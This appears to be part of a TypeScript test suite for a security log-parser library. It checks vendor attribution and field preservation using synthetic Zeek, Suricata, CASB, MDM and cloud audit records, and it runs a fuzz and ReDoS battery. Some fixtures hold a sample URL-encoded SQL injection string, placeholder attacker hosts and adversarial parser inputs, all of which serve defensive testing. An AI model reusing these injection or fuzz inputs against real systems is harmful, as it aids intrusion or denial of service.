  const zeek = P({ event_type: "connection", ts: 1754216400.1, uid: "C1", "id.orig_h": "10.4.2.15",
    "id.resp_h": "203.0.113.77", "id.resp_p": 445, proto: "tcp", conn_state: "SF" });
  if (zeek && String(zeek.parserUsed).toLowerCase().includes("suricata"))
    bad.push("a Zeek conn record is claimed by Suricata on {event_type, proto}");
  if (zeek && /undefined/.test(String(zeek.message)))
    bad.push(`a claimed record renders undefined fields into its message (${zeek.message})`);
  const tenable = P({ severity: "critical", cve: "CVE-2026-1234", host: "db01", port: 5432,
    plugin: "OpenSSL", scanner: "tenable", timestamp: "2026-08-03T10:00:00Z" });
  if (tenable && /gitlab/i.test(String(tenable.parserUsed)))
    bad.push("a Tenable finding is attributed to GitLab on a bare string `scanner`");
  // The real vendors must still land.
  const suri = P({ event_type: "alert", src_ip: "203.0.113.9", dest_ip: "10.0.0.5", dest_port: 445,
    proto: "TCP", flow_id: 12345, alert: { signature: "ET EXPLOIT SMB", signature_id: 2024, severity: 1 } });
  if (!suri || !String(suri.parserUsed).toLowerCase().includes("suricata"))
    bad.push(`a real Suricata EVE alert no longer reaches Suricata (${suri?.parserUsed})`);
  const gl = P({ id: "a1", category: "dependency_scanning", name: "Prototype Pollution in lodash",
    severity: "Critical", scanner: { id: "gemnasium", name: "Gemnasium" },
    location: { file: "package-lock.json" },
    identifiers: [{ type: "cve", name: "CVE-2019-10744" }], project_id: 42 });
  if (!gl || !/gitlab/i.test(String(gl.parserUsed)))
    bad.push(`a real GitLab security report no longer reaches GitLab (${gl?.parserUsed})`);

  ok(bad.length === 0,
    `the two live mis-attributions stay fixed in both directions${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ zeek/suricata and tenable/gitlab each land correctly");
}

// ── 3c. Detection payload: the field the rule matches on must be in the event ─
{
  console.log("\n=== the payload a rule matches on survives the parse ===");
  // Found by writing realistic records for parsers the corpus never exercised.
  // A Zeek `ssl` record came out as "[ssl] 10.4.2.15 -> 45.77.12.9 proto=" —
  // dropping the JA3 hash (the TLS client fingerprint malware families are
  // tracked by), the SNI (the C2 domain the connection actually asked for) and
  // validation_status ("self signed certificate", the classic C2 indicator).
  // A McAfee MVISION CASB external share came out as the single word "blocked",
  // with the app, the file, the recipient and the policy all dropped. And an
  // Ivanti Neurons MDM jailbreak detection was filed as IBM MaaS360, because
  // `complianceState` is generic MDM vocabulary every vendor emits.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  const ssl = P({ _path: "ssl", _system_name: "sensor01", ts: 1754216400.1, uid: "C9",
    "id.orig_h": "10.4.2.15", "id.resp_h": "45.77.12.9", "id.resp_p": 443,
    ja3: "e7d705a3286e19ea42f587b344ee6865", server_name: "evil.test",
    validation_status: "self signed certificate", established: true });
  if (!ssl) bad.push("zeek ssl: not claimed");
  else {
    const m = String(ssl.message);
    if (!/e7d705a3286e19ea42f587b344ee6865/.test(m)) bad.push("zeek ssl: the JA3 fingerprint is dropped");
    if (!/evil\.test/.test(m)) bad.push("zeek ssl: the SNI — the domain actually requested — is dropped");
    if (!/self signed/.test(m)) bad.push("zeek ssl: the certificate validation verdict is dropped");
  }
  // The other Zeek log types carry their payload too.
  const dns = P({ _path: "dns", _system_name: "s1", ts: 1754216400.1, uid: "C1",
    "id.orig_h": "10.4.2.15", "id.resp_h": "10.0.0.53", query: "kzmqoe.evil.test",
    qtype_name: "TXT", rcode_name: "NOERROR" });
  if (dns && !/kzmqoe\.evil\.test/.test(String(dns.message)))
    bad.push("zeek dns: the query — the DNS-tunnelling indicator — is dropped");
  const http = P({ _path: "http", _system_name: "s1", ts: 1754216400.1, uid: "C2",
    "id.orig_h": "10.4.2.15", "id.resp_h": "45.77.12.9", host: "evil.test",
    uri: "/a/b?c=1", method: "POST", status_code: 200, user_agent: "curl/8" });
  if (http && (!/evil\.test/.test(String(http.message)) || !/\/a\/b\?c=1/.test(String(http.message))))
    bad.push("zeek http: the host or URI is dropped");

  const casb = P({ mvision_casb: true, casb_policy: "External Sharing", cloud_app: "Box",
    actor: "mallory@corp.com", target: "outside@evil.test", fileName: "Q3-Forecast.xlsx",
    action: "blocked", severity: "high", src_ip: "203.0.113.9" });
  if (!casb) bad.push("mvision casb: not claimed");
  else {
    const m = String(casb.message);
    if (!/Q3-Forecast\.xlsx/.test(m)) bad.push("mvision casb: the shared file is dropped");
    if (!/outside@evil\.test/.test(m)) bad.push("mvision casb: the external recipient is dropped");
    if (!/Box/.test(m)) bad.push("mvision casb: the cloud app is dropped");
    if (casb.user !== "mallory@corp.com") bad.push(`mvision casb: the actor is dropped (${casb.user})`);
  }

  // Generic MDM vocabulary must not attribute one vendor's record to another.
  const ivanti = P({ enrollment_id: "enr-9001", mdm_action: "ComplianceCheck",
    deviceName: "iPhone-mallory", user: "mallory@corp.com", complianceState: "NonCompliant",
    reason: "Jailbroken device detected", osVersion: "iOS 18.2", severity: "high" });
  if (ivanti && /maas360/i.test(String(ivanti.parserUsed)))
    bad.push("ivanti mdm: an Ivanti Neurons record is attributed to IBM MaaS360 on a bare complianceState");
  // …while a real MaaS360 record still lands.
  const maas = P({ device: { udid: "u-9001", deviceName: "iPad-jsmith", os: "iPadOS 18" },
    alertType: "OutOfCompliance", complianceState: "NonCompliant", severity: "high",
    username: "jsmith@corp.com" });
  if (!maas || !/maas360/i.test(String(maas.parserUsed)))
    bad.push(`maas360: a real MaaS360 record no longer reaches its parser (${maas?.parserUsed})`);

  // An auth METHOD name is not a principal.
  const vault = P({ vault_audit: true, type: "response",
    auth: { display_name: "token", policies: ["root"], token_type: "service" },
    request: { operation: "read", path: "secret/data/prod/db-root", remote_address: "203.0.113.9" },
    time: "2026-08-03T10:00:00Z" });
  if (vault && vault.user === "token")
    bad.push("vault: the auth METHOD 'token' is stored as the principal, collapsing every token op onto one entity");

  ok(bad.length === 0,
    `the payload a detection rule matches on survives the parse${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ zeek ssl/dns/http payloads, casb object+recipient, mdm attribution, vault principal");
}

// ── 3d. Emission-derived self-routing: a parser must claim its own shape ────
{
  console.log("\n=== emission-derived records: does each parser claim its own shape? ===");
  // The corpus can only measure parsers it has a line for, and hand-writing
  // realistic records found real bugs but scales at ~15 a round against 1,436
  // unexercised identities. This derives a candidate for EVERY object parser
  // from the fields it READS — gate and emission together — and asks whether
  // dispatch routes it back to itself.
  //
  // Deriving from the EMISSION is the point. Four fixtures replaced this session
  // were derived from entry GATES, which supply the minimum to pass the guard —
  // so they encoded each guard's bug as a contract and failed the moment the
  // guard was fixed. Emission-derived records supply what the parser expects to
  // FIND, so a mismatch means a real routing problem, not a tautology.
  //
  // It found parseDuo claiming Rapid7, Jamf and KnowBe4 records (its guard let
  // through any record merely CARRYING an event_type) and parseRSANetWitnessJson
  // claiming Palo Alto Panorama, Check Point, ntopng and Varonis records (on
  // `rule_name` + an address, which is every network security product).
  const srcLines = src.split("\n");
  const fnStarts: [number, string][] = [];
  for (let i = 0; i < srcLines.length; i++) {
    const m = /^(?:export )?function (parse\w+)\(/.exec(srcLines[i]);
    if (m) fnStarts.push([i, m[1]]);
  }
  const idOf = new Map<string, string>();
  { let cur: string | null = null;
    for (const l of srcLines) {
      const m = /^(?:export )?function (parse\w+)\(/.exec(l); if (m) { cur = m[1]; continue; }
      const p = /parserUsed:\s*"([^"]+)"/.exec(l);
      if (p && cur && !idOf.has(cur)) idOf.set(cur, p[1]);
    } }
  const val = (k: string): any => {
    const s = k.toLowerCase();
    if (/(^|_)(ip|addr|address)$|ipaddress|srcip|dstip|clientip/.test(s)) return "203.0.113.9";
    if (/port$/.test(s)) return 443;
    if (/(time|date|ts)$|timestamp|_at$/.test(s)) return "2026-08-03T10:00:00Z";
    if (/id$/.test(s)) return "id-9001";
    if (/count$|^num|total|bytes$|score$/.test(s)) return 42;
    if (/severity|level|priority/.test(s)) return "high";
    if (/user|actor|principal|account|owner|login|email/.test(s)) return "mallory@corp.com";
    if (/host|device|machine|computer|node|asset|endpoint/.test(s)) return "FIN-WS-014";
    if (/file|path|object|resource|artifact|image|repo/.test(s)) return "/prod/customers.csv";
    if (/url|uri|domain|fqdn|site/.test(s)) return "https://evil.test/a";
    if (/action|verdict|disposition|status|result|outcome|state/.test(s)) return "blocked";
    if (/proto/.test(s)) return "tcp";
    return "v-" + k;
  };
  let self = 0, other = 0, generic = 0, cands = 0;
  const examples: string[] = [];
  for (let i = 0; i < fnStarts.length; i++) {
    const [start, name] = fnStarts[i];
    const end = Math.min(i + 1 < fnStarts.length ? fnStarts[i + 1][0] : srcLines.length, fileEndOfLine(start));
    const body = srcLines.slice(start, end).join("\n");
    if (!body.includes("_parseJsonMemo") && !body.includes("JSON.parse")
        && !/\(obj: any\)/.test(srcLines[start])) continue;
    const keys = new Set<string>();
    for (const m of body.matchAll(/obj\??\.(\w+)|obj\??\["([^"]+)"\]/g)) {
      const k = m[1] ?? m[2];
      if (k && k.length > 1 && !/^(?:then|now|map|find|filter|slice|split|toString|length|includes|test)$/.test(k))
        keys.add(k);
    }
    const eq: Record<string, string> = {};
    for (const m of body.matchAll(/obj\??\.(\w+)\s*!==\s*['"]([^'"]+)['"]/g)) eq[m[1]] = m[2];
    if (keys.size < 2) continue;
    const rec: Record<string, any> = {};
    for (const k of [...keys].slice(0, 24)) rec[k] = eq[k] ?? val(k);
    Object.assign(rec, eq);
    cands++;
    let r: any; try { r = parseLogLine(JSON.stringify(rec)); } catch { continue; }
    const got = String(r?.parserUsed ?? "");
    const want = idOf.get(name) ?? name;
    if (got === want) { self++; continue; }
    if (got === "json" || got === "raw") { generic++; continue; }
    other++;
    if (examples.length < 5) examples.push(`${want} -> ${got}`);
  }
  console.log(`  ${cands} candidates: ${self} self, ${other} claimed by another, ${generic} generic`);
  // A RATCHET, not a target: this may only fall. Today's number is the ceiling.
  const CEILING = 313;
  ok(other <= CEILING,
    `parsers claimed by ANOTHER parser on their own emission shape: ${other} <= ${CEILING}`
    + (other > CEILING ? " — " + examples.join("; ") : ""));
  ok(self >= 1319,
    `parsers that claim their own emission shape: ${self} >= 1319 (may only grow)`);
  if (other <= CEILING) console.log(`  ✓ self-routing ${self}, cross-claims ${other} (ceiling ${CEILING})`);

  // The two fixed this round, asserted in both directions.
  const bad: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const foreignDuo = P({ event_type: "asset_authentication", asset_id: "a-1",
    result: "blocked", user: "mallory@corp.com", ingested_at: "2026-08-03T10:00:00Z" });
  if (foreignDuo && String(foreignDuo.parserUsed) === "duo")
    bad.push("a record merely CARRYING an event_type is claimed as Duo");
  const realDuo = P({ event_type: "authentication", factor: "duo_push", result: "denied",
    reason: "user_marked_fraud", user: { name: "jsmith@corp.com" },
    access_device: { ip: "203.0.113.9" }, application: { name: "AWS Console" }, timestamp: 1754216400 });
  if (!realDuo || String(realDuo.parserUsed) !== "duo")
    bad.push(`a real Duo auth event no longer reaches duo (${realDuo?.parserUsed})`);
  const foreignNw = P({ rule_name: "Threat Prevention", src_ip: "203.0.113.9",
    dst_ip: "10.0.0.5", action: "blocked", severity: "high", device_serial: "PA-1" });
  if (foreignNw && /netwitness/i.test(String(foreignNw.parserUsed)))
    bad.push("rule_name + an address is claimed as RSA NetWitness");
  const realNw = P({ device_class: "Firewall", alert_name: "Suspicious Beacon",
    session_id: 90011, source_ip: "10.4.2.15", destination_ip: "45.77.12.9",
    destination_port: 443, action: "blocked", risk_score: 88 });
  if (!realNw || !/netwitness/i.test(String(realNw.parserUsed)))
    bad.push(`a real NetWitness record no longer reaches its parser (${realNw?.parserUsed})`);
  ok(bad.length === 0,
    `duo and netwitness claim their own records and no one else's${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ duo / netwitness correct in both directions");
}

// ── 1b. Numeric-field fuzz: a bad port value never yields a NaN/out-of-range port ──
{
  console.log("\n=== numeric-field fuzz: no parser emits a NaN or out-of-range port ===");
  // netflow-json shipped `parseInt(dst_port || 0)`; parseInt("") and
  // parseInt("https") are NaN, and flow collectors emit both. This replays
  // every corpus line with its port-ish fields mutated to the values that
  // broke it, asserting the port stays a legal UInt16 or is dropped. The fix
  // was systemic (safePort on ~88 sites); this keeps it that way.
  const BAD = ['', 'https', 'N/A', '-', '4294967296', '3.14', '0x1F', '1e10'];
  const NUMKEY = /(?:port|dport|sport|dstport|srcport)/i;
  let mutated = 0; const defects: string[] = [];
  for (const e of corpus) {
    let obj: any = null;
    try { obj = JSON.parse(e.line); } catch { /* text line */ }
    const lines: string[] = [];
    if (obj && typeof obj === "object" && !Array.isArray(obj)) {
      for (const k of Object.keys(obj)) {
        if (!NUMKEY.test(k)) continue;
        for (const b of BAD) lines.push(JSON.stringify({ ...obj, [k]: b }));
      }
    } else {
      for (const m of e.line.matchAll(/\b(\w*(?:port|dport|sport)\w*)=(\d+)/gi)) {
        for (const b of BAD) lines.push(e.line.replace(`${m[1]}=${m[2]}`, `${m[1]}=${b}`));
      }
    }
    for (const line of lines) {
      mutated++;
      let r: any; try { r = parseLogLine(line); } catch { continue; }
      if (r && r.port != null && !(Number.isInteger(r.port) && r.port >= 0 && r.port <= 65535)) {
        defects.push(`${r.parserUsed}: port=${r.port}`);
      }
    }
  }
  const uniq = [...new Set(defects)];
  ok(uniq.length === 0, `${mutated} port mutations: no NaN/out-of-range port survives${uniq.length ? " — " + uniq.slice(0, 8).join(", ") : ""}`);
  if (uniq.length === 0) console.log(`  ✓ ${mutated} port mutations across the corpus: every port a legal UInt16 or dropped`);
}

// ── 1. Adversarial battery: the whole chain, crash-free and bounded ──────────
{
  console.log("\n=== adversarial battery: no parser may throw or stall ===");
  const nasty: string[] = [
    "", " ", "\u0000", "\u0000".repeat(64),
    "{", "}", '{"a":', '{"a":"b"'.repeat(2000), "[[[[[[[[",
    JSON.stringify({ eventName: "x", eventSource: "" }),           // CloudTrail near-miss
    JSON.stringify({ event_type: "alert" }),                        // Suricata near-miss
    "<>", "<999999>", "<13>", "<13>Jan", "<13>1 - - - - - - ",
    "CEF:0|", "CEF:0|||||||", "CEF:0|a|b|c|d|e|f|" + "k=v ".repeat(5000),
    "LEEF:2.0|a|b|c|d|" + "\t".repeat(1000),
    "%-1-%:", "%ASA--:", "type=msg=audit(:):",
    "a=".repeat(10_000), ("=" + "a").repeat(10_000),
    "9".repeat(300) + "." + "9".repeat(300),
    "1.2.3.4 ".repeat(5000),
    "срочно пароль отклонён — ошибка входа 10.0.0.１",              // homoglyph digit
    "﻿<13>Mar  4 10:20:30 host app: bom-prefixed",
    "x".repeat(1_000_000),
    "\t".repeat(2000) + "1.1", // zeek-ish tab flood
  ];
  // Mutations of every corpus line: truncate mid-line, wrap in syslog, NUL-inject.
  for (const e of corpus) {
    nasty.push(e.line.slice(0, Math.max(1, e.line.length >> 1)));
    nasty.push("<134>Aug  1 12:00:00 host tag: " + e.line);
    nasty.push(e.line.replace(/[ ,|]/, "\u0000"));
  }
  let threw = 0, slow = 0, worst = 0;
  for (const line of nasty) {
    const t0 = Date.now();
    try { parseLogLine(line); } catch { threw++; }
    const dt = Date.now() - t0;
    if (dt > worst) worst = dt;
    if (dt > 250) slow++;
  }
  ok(threw === 0, `no input of ${nasty.length} made any of the ${universe.size} parsers throw (${threw} threw)`);
  ok(slow === 0, `no input stalled the chain >250ms (worst ${worst}ms — a stall here is a ReDoS on the ingest path)`);
  if (threw === 0 && slow === 0) console.log(`  ✓ ${nasty.length} adversarial inputs through all gates: 0 throws, worst ${worst}ms`);
}

// ── 3. The coverage ratchet ──────────────────────────────────────────────────
{
  console.log("\n=== claim-coverage ratchet ===");
  const exercised = [...covered].filter((c) => universe.has(c) || templatePrefixes.some((p) => c.startsWith(p)));
  const uncovered = [...universe].filter((u) => !covered.has(u)).sort();
  const pct = ((exercised.length / universe.size) * 100).toFixed(1);
  console.log(`  identities exercised by the corpus: ${exercised.length} / ${universe.size} (${pct}%)`);

  // The measured floor. Raising it requires adding corpus lines; lowering it
  // requires deleting this line in review — never silent.
    // LOWERED BY ONE, deliberately: parseSentinelOneJson's only corpus coverage
  // came from a GitLab SAST record it was MIS-CLAIMING (id+name+confidence is
  // vulnerability vocabulary, not SentinelOne's). Removing that theft removed
  // the coverage with it. Coverage bought by a mis-attribution is not coverage,
  // so the honest number is one lower — and parseSentinelOneJson now appears
  // shadowed by `sentinelone` for realistic records, which is tracked separately.
  // 2026-08-10: the eight Wazuh/OSSEC parsers were deleted along with their five
  // corpus fixtures (a0ef929). Three of them were headline-covered, so both the
  // numerator and the denominator fell. Lowering a ratchet is only ever legitimate
  // when the covered thing no longer exists — never to accommodate a regression.
  //
  // 2026-08-10, second pass: the debranding sweep removed the three remaining
  // OSSEC parsers (parseOSSEC, parseOSSECSyslog, parseOSSECJson) that the first
  // pass left behind. Universe 3832 → 3829; two of the three were headline-
  // covered, so 2557 → 2555 is exactly the deletion. The ratio rose either way
  // (66.73% → 66.73%), so nothing regressed.
  const FLOOR = 2619;
  ok(exercised.length >= FLOOR,
    `coverage may only grow: ${exercised.length} exercised ≥ floor ${FLOOR} (raise the floor when you add corpus lines)`);
  if (exercised.length >= FLOOR) console.log(`  ✓ ratchet holds (floor ${FLOOR})`);
  if (exercised.length > FLOOR + 10) {
    console.log(`  ⚠ coverage is now ${exercised.length} — RAISE the floor in tests/parser-universe.test.ts`);
  }

  // The gap list is the backlog, checked in so growth is trackable work.
  fs.writeFileSync(path.join(corpusDir, "..", "parser-coverage-gaps.txt"),
    `# Parser identities with NO corpus line exercising them.\n` +
    `# ${uncovered.length} of ${universe.size} as of the last run of tests/parser-universe.test.ts.\n` +
    `# Each entry is a parserUsed value from server/logParsers.ts. Adding a\n` +
    `# realistic line to tests/fixtures/parser-corpus/ that the parser claims\n` +
    `# removes it from this list and raises the ratchet.\n` +
    uncovered.join("\n") + "\n");
  console.log(`  gap list written: tests/fixtures/parser-coverage-gaps.txt (${uncovered.length} entries)`);
}


// ── 3e. A universal field name is not a vendor marker (behavioural) ────────
// Realistic records from eight OTHER vendors, each carrying the word the
// over-broad gate keyed on. The assertion is not "the right parser claims it"
// — most of these have no parser of their own — it is the weaker, sharper one:
// the WRONG vendor must not claim it. A record that reaches the generic JSON
// fallback is honest; a record stamped with another company's name is not.
{
  const wrongClaim: Array<{ what: string; line: string; mustNotBe: string }> = [
    { what: "Cisco WLC client association", mustNotBe: "unifi",
      line: JSON.stringify({ wlc_version: "8.10.185.0", client_mac: "00:1a:2b:3c:4d:5e",
        ssid: "CORP-WIFI", ap: "AP-3802i-lobby", event: "clientAssociated",
        timestamp: "2026-08-03T10:00:00Z" }) },
    { what: "Aruba ClearPass RADIUS auth", mustNotBe: "unifi",
      line: JSON.stringify({ mac_address: "00:1a:2b:3c:4d:5e", auth_status: "REJECT",
        enforcement_profile: "Deny Access Profile", role_name: "Guest",
        nas_ip_address: "10.4.0.11", username: "jdoe" }) },
    { what: "CodeQL code-scanning alert", mustNotBe: "semgrep-json",
      line: JSON.stringify({ rule_id: "js/sql-injection", severity: "high",
        codeql_version: "2.16.3", repo: "acme/webapp", language: "javascript",
        created_at: "2026-08-03T10:00:00Z" }) },
    { what: "Entrust nShield HSM key operation", mustNotBe: "office365",
      line: JSON.stringify({ Operation: "GenerateKey", keyId: "kmdata-a91f",
        objectLabel: "tls-signing-2026", module: "nShield Connect XC #1",
        eventType: "SecurityWorldOp" }) },
    { what: "F5 BIG-IP ASM blocked injection", mustNotBe: "parseGremlinJson",
      line: JSON.stringify({ attack_type: "SQL-Injection", sig_name: "SQL-INJ sig 200000073",
        unit_hostname: "bigip-dmz-01", ip_client: "203.0.113.9",
        management_ip_address: "10.4.0.5", request: "GET /login?id=1%27+OR+1%3D1" }) },
    { what: "gosec Go SAST finding", mustNotBe: "parseSplunkNotableJson",
      line: JSON.stringify({ rule_id: "G404", severity: "HIGH", confidence: "MEDIUM",
        gosec_version: "2.19.0", package: "internal/token", repo: "acme/api" }) },
    { what: "Pingdom uptime check", mustNotBe: "parseCheckovB166Json",
      line: JSON.stringify({ check_id: 8471123, check_name: "www.acme.com HTTPS",
        check_type: "http", status: "down", response_time: 0,
        pingdom_version: "3" }) },
    { what: "CyberArk EPM policy event", mustNotBe: "parseAppDynamicsJson",
      line: JSON.stringify({ applicationName: "powershell.exe", epm_policy_id: "P-4471",
        cyberark_epm: true, policyName: "Block Unsigned Scripts", agentId: "EPM-8812" }) },
    { what: "Jamf Pro managed-device policy", mustNotBe: "parseStackRoxB210Json",
      line: JSON.stringify({ policy_id: 442, jamfpro_device_id: "D-1187",
        jamf_management_id: "8f2c-11ee", policy_name: "FileVault Enforcement" }) },
    { what: "Vormetric CipherTrust policy", mustNotBe: "parseStackRoxB210Json",
      line: JSON.stringify({ policy_id: "POL-77", ciphertrust_event: "GuardPointDenied",
        product: "vormetric", source_host: "db-prod-02" }) },
  ];
  for (const c of wrongClaim) {
    let r: any = null;
    try { r = parseLogLine(c.line); } catch { /* a throw is caught below as a miss */ }
    ok(!!r, `3e: ${c.what} parses without throwing`);
    ok(r?.parserUsed !== c.mustNotBe,
      `3e: ${c.what} is not claimed by ${c.mustNotBe} (got ${r?.parserUsed})`);
    // Whatever claims it, the record must not come out blank.
    ok(!!String(r?.message ?? "").trim(), `3e: ${c.what} still carries a message`);
  }
}


// ── 3f. A record carrying its OWN vendor's marker is not claimed by another ─
// The sharpest signal in the cross-claim list: a record that literally contains
// parser B's exclusive field name — `hubble_version`, `ciphertrust_event`,
// `upid` — was still being claimed by parser A. No amount of vendor knowledge
// is needed to call that wrong.
{
  const notClaimedBy: Array<{ what: string; line: string; mustNotBe: string }> = [
    { what: "Suricata EVE alert", mustNotBe: "parseGuardicoreB276Json",
      line: JSON.stringify({ timestamp: "2026-08-03T10:00:00.000000+0000", flow_id: 1836472910384756,
        event_type: "alert", src_ip: "203.0.113.9", src_port: 44122, dest_ip: "10.4.0.21",
        dest_port: 445, proto: "TCP",
        alert: { signature: "ET EXPLOIT SMB Remote Code Execution", signature_id: 2024217,
                 category: "Attempted Administrator Privilege Gain", severity: 1 } }) },
    { what: "Cilium Hubble flow", mustNotBe: "parseGuardicoreB276Json",
      line: JSON.stringify({ hubble_version: "1.15.3", flow_id: "88213",
        verdict: "DROPPED", source: { namespace: "prod", pod_name: "api-7d9f" },
        destination: { namespace: "data", pod_name: "postgres-0" },
        l4: { TCP: { destination_port: 5432 } } }) },
    { what: "Microsoft Teams channel event", mustNotBe: "parseDefenderIoTExtJson",
      line: JSON.stringify({ vendor: "microsoft", teams_version: "1.6.00.4472",
        TeamName: "Finance", ChannelName: "payments", Operation: "MessageSent",
        UserId: "jdoe@contoso.com" }) },
    { what: "Proxmox VE task", mustNotBe: "parseTailscaleJson",
      line: JSON.stringify({ type: "vzdump", node: "pve-01", user: "root@pam",
        upid: "UPID:pve-01:0011AF3C:0A2B4E19:66AF12C0:vzdump:104:root@pam:",
        exitstatus: "OK", starttime: 1754215200 }) },
    { what: "MLflow training run", mustNotBe: "parseLitmusChaosJson",
      line: JSON.stringify({ experiment_name: "fraud-model-v3", mlflow_version: "2.13.0",
        run_id: "a91f4c2b7d8e", metric_key: "auc", metric_value: 0.913,
        status: "FINISHED" }) },
    { what: "Vormetric CipherTrust GuardPoint denial", mustNotBe: "parseJamfProB215Json",
      line: JSON.stringify({ ciphertrust_event: "GuardPointDenied", policy_id: "POL-77",
        product: "vormetric", source_host: "db-prod-02", user: "svc_etl",
        resource: "/data/pii/customers.tbl" }) },
    { what: "AWS Detective finding", mustNotBe: "parseNewRelicSecurityJson",
      line: JSON.stringify({ title: "Unusual API calls from a new IP",
        entityArn: "arn:aws:iam::123456789012:role/deploy", policy: "detective-default",
        severity: "HIGH", accountId: "123456789012" }) },
    { what: "Azure OpenAI deployment call", mustNotBe: "parsePrismaCloudJson",
      line: JSON.stringify({ aoai_version: "2024-06-01", deployment: "gpt-4o-prod",
        resourceId: "/subscriptions/aa/resourceGroups/rg1/providers/Microsoft.CognitiveServices/accounts/aoai-1",
        tokens_used: 4211, policy_name: "content-filter-default" }) },
    { what: "Windows Defender detection", mustNotBe: "parseCrowdStrikeOverWatchJson",
      line: JSON.stringify({ ThreatID: 2147735503, ThreatName: "Trojan:Win32/Wacatac.B!ml",
        SeverityName: "Severe", ActionName: "Quarantine", DetectionSource: "Real-Time Protection",
        ComputerName: "FIN-WS-014" }) },
  ];
  for (const c of notClaimedBy) {
    let r: any = null;
    try { r = parseLogLine(c.line); } catch { /* recorded as a miss below */ }
    ok(!!r, `3f: ${c.what} parses without throwing`);
    ok(r?.parserUsed !== c.mustNotBe,
      `3f: ${c.what} is not claimed by ${c.mustNotBe} (got ${r?.parserUsed})`);
    ok(!!String(r?.message ?? "").trim(), `3f: ${c.what} still carries a message`);
  }
}


// ── 3g. `threatName`, `DeviceId`, `db_user`: the category's shared words ────
{
  const notClaimedBy: Array<{ what: string; line: string; mustNotBe: string }> = [
    { what: "Kaspersky endpoint detection", mustNotBe: "google-cloud-ids-json",
      line: JSON.stringify({ threatName: "HEUR:Trojan.Multi.GenBadur.genw",
        detectionResult: "Blocked", severity: "High", host: "FIN-WS-014",
        objectName: "C:\\Users\\jdoe\\Downloads\\invoice.exe" }) },
    { what: "Trellix ENS detection", mustNotBe: "parseTaniumThreatJson",
      line: JSON.stringify({ threatName: "GenericRXAA-FA!8C2E", mitigation: "Cleaned",
        hostname: "FIN-WS-014", severity: "high", productName: "Trellix Endpoint Security" }) },
    { what: "Avast/AVG detection", mustNotBe: "parseTaniumThreatJson",
      line: JSON.stringify({ threatType: "Win32:Malware-gen", threatName: "Win32:Malware-gen",
        filePath: "C:\\Temp\\svc.exe", hostname: "FIN-WS-014", action: "quarantined" }) },
    { what: "Matrix42 Empirum UEM event", mustNotBe: "defender",
      line: JSON.stringify({ matrix42_version: "10.1", empirum: true, uem: "Empirum",
        DeviceId: "D-8812", event: "SoftwareDeploymentFailed", severity: "medium" }) },
    { what: "CrowdStrike Falcon Device Control USB block", mustNotBe: "defender",
      line: JSON.stringify({ DeviceId: "9f2c11ee4a7b48d1", USBVendorId: "0781",
        USBProductId: "5583", Policy: "Block Mass Storage", action: "blocked",
        falcon: true, ComputerName: "FIN-WS-014" }) },
    { what: "SentinelOne Ranger discovery", mustNotBe: "parseTenableOTJson",
      line: JSON.stringify({ sentinelone: true, deviceType: "IoT Camera",
        macAddress: "00:1a:2b:3c:4d:5e", ip: "10.20.30.99", vendor: "Axis Communications",
        openPorts: [80, 554], severity: "medium" }) },
    { what: "Claroty OT platform alert", mustNotBe: "parseMSDefenderCloudAppsJson",
      line: JSON.stringify({ claroty_version: "4.6", network_id: "OT-ZONE-3",
        asset_type: "PLC", alert_id: "A-9911", policy_id: "P-42",
        description: "Unauthorized configuration download" }) },
    { what: "SolarWinds DAM record", mustNotBe: "parseIbmGuardiumExtJson",
      line: JSON.stringify({ swdam_instance: "SQL-PROD-01", swdam_event: "PolicyViolation",
        swdam_severity: "high", swdam_policy: "PII Table Access",
        db_user: "svc_report", db_name: "customers" }) },
    { what: "Contrast Security IAST finding", mustNotBe: "parseCoralogixJson",
      line: JSON.stringify({ applicationName: "payments-api", cwe: "CWE-89",
        cweId: 89, ruleName: "sql-injection", severity: "Critical",
        request: { uri: "/api/orders", verb: "POST" } }) },
    { what: "HarfangLab EDR detection", mustNotBe: "parseVectraB226Json",
      line: JSON.stringify({ agent_id: "hlab-8812", local_ip: "10.4.0.21",
        detection_id: "D-4471", threat_score: 78, process_name: "rundll32.exe",
        rule_name: "Suspicious LOLBin execution" }) },
    { what: "Tenable OT PLC vulnerability", mustNotBe: "parseTenableSCJson",
      line: JSON.stringify({ asset: "PLC-LINE3-S71500", ip: "10.20.30.41",
        vendor: "Siemens", protocol: "S7Comm", plugin_id: "500412",
        cve: "CVE-2023-38380", severity: "high", purdue_level: 2,
        controller: "CPU 1516-3 PN/DP" }) },
  ];
  for (const c of notClaimedBy) {
    let r: any = null;
    try { r = parseLogLine(c.line); } catch { /* recorded as a miss below */ }
    ok(!!r, `3g: ${c.what} parses without throwing`);
    ok(r?.parserUsed !== c.mustNotBe,
      `3g: ${c.what} is not claimed by ${c.mustNotBe} (got ${r?.parserUsed})`);
    ok(!!String(r?.message ?? "").trim(), `3g: ${c.what} still carries a message`);
  }
}


// ── 3h. A denial must not look like a success on the verdict field ─────────
// `action` is this schema's verdict field — the CSV synonym map says so
// (`outcome: "action"`) and 225 rule predicates read it that way. Four of the
// most security-critical sources there are were putting the OPERATION there, so
// the denied call and the successful one were byte-identical on the only field
// a rule can ask "was this allowed?".
{
  const pairs: Array<{ what: string; ok: any; denied: any }> = [
    { what: "CloudTrail sts:AssumeRole",
      ok: { eventName: "AssumeRole", eventSource: "sts.amazonaws.com",
            userIdentity: { arn: "arn:aws:iam::123456789012:user/jdoe", type: "IAMUser" },
            sourceIPAddress: "203.0.113.9", awsRegion: "us-east-1",
            eventTime: "2026-08-03T10:00:00Z" },
      denied: { eventName: "AssumeRole", eventSource: "sts.amazonaws.com",
            errorCode: "AccessDenied", errorMessage: "User is not authorized",
            userIdentity: { arn: "arn:aws:iam::123456789012:user/jdoe", type: "IAMUser" },
            sourceIPAddress: "203.0.113.9", awsRegion: "us-east-1",
            eventTime: "2026-08-03T10:00:00Z" } },
    { what: "Okta admin app access",
      ok: { eventType: "user.session.access_admin_app", outcome: { result: "SUCCESS" },
            actor: { alternateId: "jdoe@corp.com" }, client: { ipAddress: "203.0.113.9" },
            published: "2026-08-03T10:00:00.000Z" },
      denied: { eventType: "user.session.access_admin_app",
            outcome: { result: "DENY", reason: "Denied by policy" },
